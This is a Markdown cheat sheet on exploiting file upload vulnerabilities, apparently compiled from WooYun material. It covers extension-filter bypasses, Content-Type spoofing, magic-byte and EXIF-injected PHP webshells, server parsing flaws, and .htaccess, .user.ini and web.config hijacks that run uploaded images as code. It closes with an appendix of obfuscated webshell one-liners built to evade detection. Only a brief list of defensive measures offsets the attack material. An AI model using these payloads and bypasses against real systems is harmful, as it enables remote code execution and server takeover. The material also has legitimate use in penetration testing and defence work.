# Web Security – File Upload Vulnerability

> Source: WooYun Vulnerability Database | extracted from web-file-infra.md

## I. File Upload Vulnerability

### 1.1 The Nature of the Vulnerability

```
Attack chain: Upload point discovery → Detection bypass → Path acquisition → Parsing and exploitation → Webshell execution
mission success rate= P(Bypass detection) × P(getpath) × P(Analytical operation)
```

Core contradiction: functional requirements (allowing uploads) versus security requirements (restricting execution). Most defensive measures focus solely on "bypassing detection" and overlook path leakage and parsing configuration vulnerabilities.

### 1.2 Upload Point Recognition

| Upload point type | Frequency | Risk | Typical path |
|-----------|------|------|---------|
| Rich-text editor | 42% | Very high | `/fckeditor/`, `/ewebeditor/`, `/ueditor/` |
| Profile picture upload | 18% | High | `/upload/avatar/`, `/member/uploadfile/` |
| Attachment/Document | 15% | High | `/uploads/`, `/attachment/` |
| Backend Features | 12% | Very High | `/admin/upload/`, `/system/upload/` |
| Import function | 5% | High | `/import/`, `/excelUpload/` |

Editor test path:

| Editor | Test Path | Upload Interface |
|-------|---------|---------|
| FCKeditor | `/FCKeditor/editor/filemanager/browser/default/connectors/test.html` | `/connectors/jsp/connector` |
| eWebEditor | `/ewebeditor/admin/default.jsp` | `/uploadfile/` |
| UEditor | `/ueditor/controller.jsp?action=config` | `/ueditor/controller.jsp` |

### 1.3 Bypass Techniques – File Extensions

Blacklist bypass quick-reference table:

| Tips | PHP | ASP/ASPX | JSP |
|-----|-----|----------|-----|
| Case | `.Php .pHp` | `.Asp .aSp` | `.Jsp .jSp` |
| Double writing | `.pphphp` | `.asaspp` | `.jsjspp` |
| Special suffix | `.php3 .php5 .phtml .phar` | `.asa .cer .cdx` | `.jspx .jspa` |
| Space/Period | `.php .` | `.asp.` | `.jsp.` |
| ::$DATA | N/A | `.asp::$DATA` | N/A |
|%00 truncation | `.php%00.jpg` | `.asp%00.jpg` | `.jsp%00.jpg` |
| Semicolon (IIS) | N/A | `.asp;.jpg` | N/A |
| Line break (Apache) | `.php\x0a` | N/A | N/A |

Methods for bypassing whitelists:

| Technology | Principle | Conditions |
|-----|------|------|
| Vulnerability Analysis | Upload files on the whitelist but they are parsed in a special way | IIS/Apache/Nginx vulnerabilities |
| Apache multiple suffixes | `shell.php.jpg` is parsed as php | Apache multiple suffix configuration |
|%00 truncation | `shell.php%00.jpg` | PHP <5.3.4 |
| Upload configuration file | Uploaded: `.htaccess`/`.user.ini` | Allowed file types: txt/configuration files |
| Image: Ma + LFI | Uploaded image file includes content | An LFI vulnerability is present |

### 1.4 Bypass Techniques – MIME/Content-Type

```
To bypass this, simply modify the Content-Type to the following value:
image/jpeg | image/gif | image/png | image/bmp
application/octet-stream (be in common use)

Example of Burp interception and modification:
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: image/jpeg    <-- Key Amendments
```

### 1.5 Bypass Techniques – File Header/Content Detection

Common file magic numbers:

| Type | Magic Number (Hex) | ASCII |
|-----|-------------------|-------|
| JPEG | `FF D8 FF` | No readable ASCII |
| PNG | `89 50 4E 47` | .PNG |
| GIF | `47 49 46 38` | GIF8 |
| BMP | `42 4D` | BM |
| PDF | `25 50 44 46` | %PDF |
| ZIP | `50 4B 03 04` | PK.. |

Image created by Ma:

```bash
# Method 1: Simply add a file header
GIF89a<?php system($_POST['cmd']); ?>

# Method 2: Merge files
copy /b image.gif+shell.php shell.gif      # Windows
cat image.gif shell.php > shell.gif         # Linux

# Method 3: EXIF injection
exiftool -Comment='<?php system($_GET["cmd"]); ?>' image.jpg
```

### 1.6 Web Server Parsing Vulnerability

```
IIS 5.x/6.0:
  Table of Contents Analysis: /shell.asp/1.jpg     -> Parsed as ASP
  File parsing: shell.asp;.jpg       -> Parsed as ASP
  Analysis of deformity: shell.asp.jpg        -> It may be parsed as ASP.

Apache:
  Multiple suffixes: shell.php.xxx          -> Analyze from right to left
  .htaccess: AddType application/x-httpd-php .jpg
  Line-break parsing: shell.php%0a         -> CVE-2017-15715

Nginx:
  Analysis of deformity: /1.jpg/shell.php     -> cgi.fix_pathinfo=1
  Empty byte: shell.jpg%00.php       -> Vulnerabilities in older versions

Tomcat:
  PUTmethod: PUT /shell.jsp/       -> CVE-2017-12615
```

### 1.7 Analysis of Configuration File Hijacking

```apache
# .htaccess: Configure the system to parse.jpg files as PHP files.
<FilesMatch "\.jpg$">
  SetHandler application/x-httpd-php
</FilesMatch>
```

```ini
# .user.ini (PHP-FPM): Automatically includes the image backdoor.
auto_prepend_file=/var/www/html/uploads/shell.jpg
```

```xml
<!-- web.config (IIS): Enable JPG files to be processed by FastCGI-->
<handlers>
  <add name="PHP" path="*.jpg" verb="*" modules="FastCgiModule"
       scriptProcessor="C:\php\php-cgi.exe" resourceType="Unspecified" />
</handlers>
```

### 1.8 Utilization of Competitive Conditions

```
Principle: There is a time delay between uploading and deletion.
Usage: Multithreaded uploading and access, with malicious code executed before deletion.
Technique: The malicious file first generates a new file in another location; this new file is not deleted by the cleanup mechanism.
```

### 1.9 Defensive Measures

1. Whitelist validation: Only specific file extensions (`.jpg .png .gif .pdf`) are allowed.
2. Multi-layer verification: file extension + MIME type (finfo_file) + file header + getimagesize
3. File renaming: `uniqid + Fixed file extension`, completely remove the original file name.
4. Execution prohibited: Script execution is disabled in the upload directory.
5. Minimum privilege: `chmod 0644`; web users cannot execute anything.
6. Check before store: Verify before storing data; use atomic operations to prevent race conditions.
7. Path hiding: Do not return the full path; use a CDN or randomize the URL.

---


---
## Appendix: Quick Reference Guide to Webshell Anti-Detection Techniques

## Appendix B: Quick Reference Guide to Techniques for Evading Detection in Webshells

```php
$a = 'as'.'sert'; $a($_POST['x']);                    // Variable concatenation
array_map('ass'.'ert', array($_POST['x']));            // Callback function
$f = create_function('', $_POST['x']); $f();           // Dynamic function
set_exception_handler('system');                        // exception handling
throw new Exception($_POST['cmd']);
```

